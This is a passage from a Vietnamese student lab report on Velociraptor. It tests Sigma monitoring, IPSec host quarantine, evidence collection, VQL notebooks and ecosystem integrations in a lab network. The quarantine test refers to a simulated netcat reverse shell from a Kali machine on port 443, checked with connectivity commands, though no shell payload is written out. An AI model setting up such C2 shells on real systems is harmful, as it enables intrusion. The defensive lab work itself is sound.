Thao tác: bật monitoring trước, chờ khoảng một phút, chạy Resolve-DnsName trên PC01, rồi mở
bảng event của client trong GUI và chờ qua một lô gửi
Chụp: bảng event, thấy được tên miền và mốc thời gian
Mong đợi: có dòng chứa tên miền đó. Chưa thấy thì chờ thêm qua mốc 120 giây rồi mới kết luận.
Nếu sau vài phút vẫn rỗng thì kiểm lại bảng monitoring bằng chính nút Update client
monitoring table xem artifact có nằm trong label group đang áp cho máy này không
[END OF DELETE]

![Kết quả artifact Server.Import.CuratedSigma và bảng event có rule Sigma khớp]()
*Hình 16. Nạp bộ rule Sigma curated và một lần rule khớp.*
-> rule Sigma chạy ngay trên endpoint theo log source, nên server chỉ nhận dòng đã khớp chứ
không nhận toàn bộ log

[DELETE HERE]
Thao tác: GUI -> Server Artifacts -> Server.Import.CuratedSigma -> Launch, đọc tab Log; sau
đó bật artifact monitoring dùng Sigma và sinh lại một hành vi đơn giản trên PC01 để lấy một
lần khớp
Chụp: hai phần, kết quả import và một dòng event có tên rule
Mong đợi: tab Log của import không có dòng lỗi mạng. Nếu không có lần khớp nào thì ghi thẳng
là chưa tạo ra được hành vi khớp rule, đừng kết luận engine không chạy
[END OF DELETE]

### 4.6. Cách ly máy nhiễm nhưng vẫn điều tra được

Mục tiêu: thử tính năng ứng cứu, đây là chỗ Velociraptor làm được việc của một giải pháp
endpoint protection chứ không chỉ quan sát.

Cơ chế theo tài liệu: bấm **Quarantine Host** thì client được gắn label `Quarantine`, query
monitoring `Windows.Remediation.QuarantineMonitor` thấy label đó liền chạy
`Windows.Remediation.Quarantine`, artifact này áp một policy IPSec để chỉ cho máy nói chuyện
với server Velociraptor. Bỏ label thì artifact chạy lại với tham số `RemovePolicy` và mở lại
mạng. Trên Linux thì artifact là `Linux.Remediation.Quarantine` và phụ thuộc `nftables`.

**[PC01 - PowerShell admin]**
```powershell
ping <IP DC01>                                            # dịch vụ domain, khác vùng
```

**[PC01 - PowerShell admin]**
```powershell
Test-NetConnection -ComputerName <IP SRV> -Port 445       # file server, luồng nghiệp vụ
```

**[PC01 - PowerShell admin]**
```powershell
Test-NetConnection -ComputerName <IP KALI> -Port 443      # đường về C2 ngoài WAN
```

![Ping ra máy khác thất bại sau khi quarantine, trong khi GUI vẫn thu thập được từ PC01]()
*Hình 17. Máy bị cách ly nhưng server vẫn điều khiển được nó.*
-> ba luồng của PC01 đều chết: domain, file server và đường ra KALI, trong khi một lần thu
thập artifact mới trên PC01 vẫn trả kết quả, nghĩa là đường về server được giữ lại có chủ ý

[DELETE HERE]
Thao tác: để phiên shell 443 của ca 4.2 còn mở, GUI -> client PC01 -> bấm Quarantine Host;
chờ label Quarantine xuất hiện rồi chạy ba lệnh trên PC01, gõ từng lệnh một, sau đó quay sang
GUI thu thập lại Generic.Client.Info
Chụp: hai cửa sổ, ba kết quả thất bại trên PC01 và kết quả thu thập thành công trong GUI
Mong đợi: ping timeout, hai lần TcpTestSucceeded False, cửa sổ nc trên KALI mất phiên, mà thu
thập vẫn chạy. Tài liệu không bảo đảm quarantine chạy được
trên máy đã bị hỏng nặng, nên nếu ping vẫn đi thì đọc log của artifact Quarantine trước khi
kết luận. Nhớ bỏ label Quarantine sau khi chụp xong để các ca sau còn chạy được
[END OF DELETE]

### 4.7. Thu thập bằng chứng: qua client và qua offline collector

Mục tiêu: thử hai đường lấy bằng chứng, một đường có client và một đường không.

Đường có client: dùng **VFS** của PC01 để xem cây file rồi tải chính file payload về server,
và thu thập `Windows.KapeFiles.Targets` để lấy một bộ file forensic theo target có sẵn. Tài
liệu nhắc artifact này không hậu xử lý gì, chỉ gom file theo glob, nên phải đặt timeout và
hạn mức upload dè dặt.

Đường không có client: dùng trình dựng offline collector trên trang **Server Artifacts** để
sinh binary thu thập, chạy nó trên một máy không cài client, rồi nạp file ZIP kết quả vào
server bằng artifact `Server.Utils.ImportCollection`. Tài liệu đánh dấu artifact này là
experimental.

![File payload tải về từ VFS của PC01 và kết quả KapeFiles.Targets]()
*Hình 18. Lấy bằng chứng từ endpoint qua client.*
-> file lấy về nằm trong phần upload của collection, có đường dẫn gốc trên endpoint kèm theo

[DELETE HERE]
Thao tác: GUI -> client PC01 -> VFS, đi tới thư mục chứa payload, tải file về; sau đó thu
thập Windows.KapeFiles.Targets với một target nhỏ để đỡ nặng mạng
Chụp: cây VFS có file được chọn, và tab file đã upload của collection
Mong đợi: file tải về được. Nếu cây VFS rỗng thì phải bấm làm mới thư mục đó trước, vì VFS
chỉ hiện thứ đã được client liệt kê
[END OF DELETE]

![Offline collector chạy trên máy không cài client và kết quả nạp lại vào server]()
*Hình 19. Thu thập không cần client rồi nạp ngược vào server.*
-> cùng một bộ artifact chạy được ở cả hai đường, khác nhau ở chỗ kết quả đi về server ngay
hay đi qua file ZIP

[DELETE HERE]
Thao tác: dựng collector trong GUI, copy binary sang máy đích, chạy nó, mang file ZIP về
thư mục trên VELO, rồi chạy Server.Utils.ImportCollection trỏ vào đường dẫn ZIP đó
Chụp: cửa sổ chạy collector trên máy đích và collection mới xuất hiện trong GUI sau import
Mong đợi: ZIP sinh ra và import không lỗi. Nếu trình dựng không tải được binary từ GitHub
thì VELO không ra được internet, phải upload binary tay như ở mục 2.3
[END OF DELETE]

### 4.8. Hậu xử lý kết quả trong Notebook

Mục tiêu: thử phần phân tích trên server, chỗ biến nhiều bảng rời thành một câu trả lời.

**[Notebook của hunt trong GUI - cell VQL]**
```sql
SELECT OSPath, count() AS Hits FROM hunt_results(hunt_id="<hunt id của ca 4.3>")
GROUP BY OSPath ORDER BY Hits DESC
```

**[Notebook server trong GUI - cell VQL]**
```sql
SELECT client_id, os_info.hostname AS Hostname FROM clients(search="label:Quarantine")
```

![Hai cell notebook với kết quả gom nhóm và kết quả tìm client theo label]()
*Hình 20. Hậu xử lý bằng VQL ngay trên server.*
-> `hunt_results()` đọc kết quả của cả hunt trong một câu query, còn `clients(search=...)`
dùng index label nên không phải quét hết danh sách client

[DELETE HERE]
Thao tác: mở notebook của hunt ở ca 4.3, thêm một cell VQL, dán câu query đầu, chạy; mở
notebook server rồi chạy câu thứ hai. Thay hunt id bằng id thật đọc từ trang hunt
Chụp: hai cell cùng kết quả của nó
Mong đợi: cell đầu ra bảng gom nhóm. Notebook có hạn thời gian chạy 10 phút, query nặng quá
thì chuyển thành server artifact. Nếu cell thứ hai rỗng thì lúc đó không còn máy nào mang
label Quarantine, đó là kết quả đúng chứ không phải lỗi
[END OF DELETE]

## 5. Các giải pháp liên quan trong hệ sinh thái Velociraptor (yêu cầu 5)

### 5.1. Mở rộng nội dung phát hiện

- **Artifact Exchange**: nơi cộng đồng DFIR chia sẻ artifact, lấy về dùng lại thay vì tự viết
  VQL từ đầu.
- **Artifact pack**: một bộ artifact gói lại, nạp qua GUI hoặc nạp file ZIP bằng cờ
  `--definitions`.
- **Sigma**: engine dựng sẵn qua plugin `sigma()`, nhận `rules` và `log_sources` lấy từ
  `sigma_log_sources()`, map tên field bằng VQL lambda.
- **Bộ rule curated và Sigma Editor**: Velociraptor xuất bản bộ rule riêng, nạp bằng
  `Server.Import.CuratedSigma`; bản 0.74 thêm Sigma Models và trình soạn rule trong GUI.
- **Hayabusa**: đường cũ để chạy Sigma trước khi có engine dựng sẵn, artifact
  `Windows.Hayabusa.Monitoring` vẫn được tài liệu dẫn làm ví dụ.

### 5.2. Ghép tool DFIR khác vào qua cơ chế tools

- Artifact khai được phụ thuộc vào binary ngoài, Velociraptor tự upload binary đó xuống
  endpoint, cập nhật khi cần và cache lại.
- Nhờ vậy các tool như **Nextron Thor**, **Cyber Triage** hay **Hayabusa** đẩy xuống endpoint
  và điều phối bằng hunt được, Velociraptor đóng vai bộ phân phối và thu kết quả.
- Offline collector cũng khởi chạy được từ EDR hoặc tool quản trị từ xa đang có sẵn.

### 5.3. Đưa dữ liệu ra hệ thống phân tích khác

- Xuất ra **Timesketch** để dựng timeline, ra file **Zip**, ra **cloud backup**, hoặc đẩy
  sang **Splunk** và **Elastic**.
- Tài liệu nói rõ nguồn thời gian thực như ETW, process log hay Sysmon thì thường nên đẩy
  sang Elastic hoặc Splunk, còn Velociraptor lọc và làm giàu ngay trên endpoint rồi mới gửi
  nên số dòng gửi đi ít mà giá trị cao hơn.

=> trong mô hình của đồ án, chỗ ghép hợp lý là VELO đẩy event đã lọc sang một SIEM nếu lớp
sau có SIEM; phần này em chỉ trình bày, chưa dựng trong lab.

### 5.4. Tự động hoá quanh server

- **API gRPC**: điều khiển Velociraptor và đọc kết quả từ Python, Go hay Java, dùng file cấu
  hình api_client riêng.
- **Notebook và server artifact**: hai đường chạy VQL phía server được khuyến nghị; notebook
  giới hạn 10 phút mỗi query, việc dài thì đóng thành server artifact.
- Tài liệu khuyên **không** chạy `velociraptor query` cho các plugin quản trị như
  `collect_client()`, vì server đang chạy sẽ không biết datastore vừa bị đổi.
- `label()` và `hunt_add()` cho phép tự gắn label hoặc tự thêm máy vào hunt theo phát hiện,
  tức là làm được vòng triage tăng dần mà không cần người bấm từng máy.

### 5.5. Chỗ Velociraptor không làm thay AV hay EDR thương mại

- Velociraptor mạnh ở nhìn thấy, thu thập và ứng cứu; nó không có engine chặn file theo
  signature và không tự diệt mã độc như Defender.
- Trong mô hình của đồ án, Defender giữ phần chặn trên PC01 và PC02, Velociraptor giữ phần
  nhìn thấy toàn mạng và phần cách ly.
- Quarantine phụ thuộc hệ điều hành: Windows dùng IPSec, Linux cần `nftables`, macOS không có
  artifact quarantine, nên em không viết là cách ly được mọi endpoint.
- Hunt sinh dữ liệu rất nhanh nên tài liệu khuyên chọn artifact trả vài dòng mỗi máy thay vì
  gom file thô; đây là giới hạn thiết kế phải tôn trọng khi quy mô lớn hơn lab.

### 5.6. Vị trí của Velociraptor trong hệ sinh thái nhà cung cấp

- Dự án do Velocidex phát triển và hiện nằm dưới Rapid7, bản thân Velociraptor vẫn là mã
  nguồn mở; các bài viết phát hành bản mới được đăng trên cả trang của Rapid7.
- Một số nền tảng khác có extension chạy Velociraptor trong hạ tầng của họ, ví dụ tài liệu
  của LimaCharlie có trang riêng cho Velociraptor. Em đọc được trên tài liệu của họ, chưa
  kiểm trong lab.

## 6. Phần chưa chắc, sẽ kiểm khi làm (tuỳ chọn)

- **Phiên bản**: số bản mới nhất em đọc trên trang docs là 0.77.3, trước khi tải em xem lại
  trang Downloads vì bản này có sửa CVE.
- **Lệnh đóng gói client Linux**: `config client` và `debian client` em phải xác nhận bằng
  `./velociraptor --help-long` trên đúng bản đã tải, chưa kiểm được từ máy soạn báo cáo.
- **Tên dịch vụ trên Windows**: tài liệu gọi là "Velociraptor Service", em đọc tên thật bằng
  `Get-Service` rồi mới ghi.
- **Tên menu, tên tab trong GUI**: em ghi theo tài liệu quickstart, nếu bản thực tế đổi chữ
  thì em sửa lại theo đúng chữ trên màn hình và ghi chú chỗ lệch.
- **Tài nguyên host**: bảy máy ảo cộng pfSense cần khoảng 18-22 GB RAM. Nếu host không đủ,
  em cắt theo thứ tự: bỏ máy ADMIN và dùng host làm máy quản trị qua SSH tunnel, rồi bỏ DC01
  và dồn DNS với file server vào SRV; cắt tới đâu em ghi rõ trong báo cáo là đã thu hẹp tới
  đó, vì bỏ DC01 là mất luôn mục 2.5 đẩy MSI bằng GPO.

## 7. Tài liệu tham khảo

- Velociraptor Overview: https://docs.velociraptor.app/docs/overview/
- Deployment: https://docs.velociraptor.app/docs/deployment/
- Quickstart: https://docs.velociraptor.app/docs/deployment/quickstart/
- Managing Clients: https://docs.velociraptor.app/docs/clients/
- Client Monitoring: https://docs.velociraptor.app/docs/clients/monitoring/
- Host Quarantine: https://docs.velociraptor.app/docs/clients/quarantine/
- Hunting: https://docs.velociraptor.app/docs/hunting/
- Artifacts: https://docs.velociraptor.app/docs/artifacts/
- Server Automation: https://docs.velociraptor.app/docs/server_automation/
- Offline Collections: https://docs.velociraptor.app/docs/deployment/offline_collections/
- Artifact reference `Windows.System.Pslist`:
  https://docs.velociraptor.app/artifact_references/pages/windows.system.pslist/
- Artifact reference `Windows.Network.Netstat`:
  https://docs.velociraptor.app/artifact_references/pages/windows.network.netstat/
- Artifact reference `Windows.Search.FileFinder`:
  https://docs.velociraptor.app/artifact_references/pages/windows.search.filefinder/
- Artifact reference `Windows.Detection.Yara.Process`:
  https://docs.velociraptor.app/artifact_references/pages/windows.detection.yara.process/
- Artifact reference `Windows.KapeFiles.Targets`:
  https://docs.velociraptor.app/artifact_references/pages/windows.kapefiles.targets/
- VQL reference `sigma()`: https://docs.velociraptor.app/vql_reference/popular/sigma
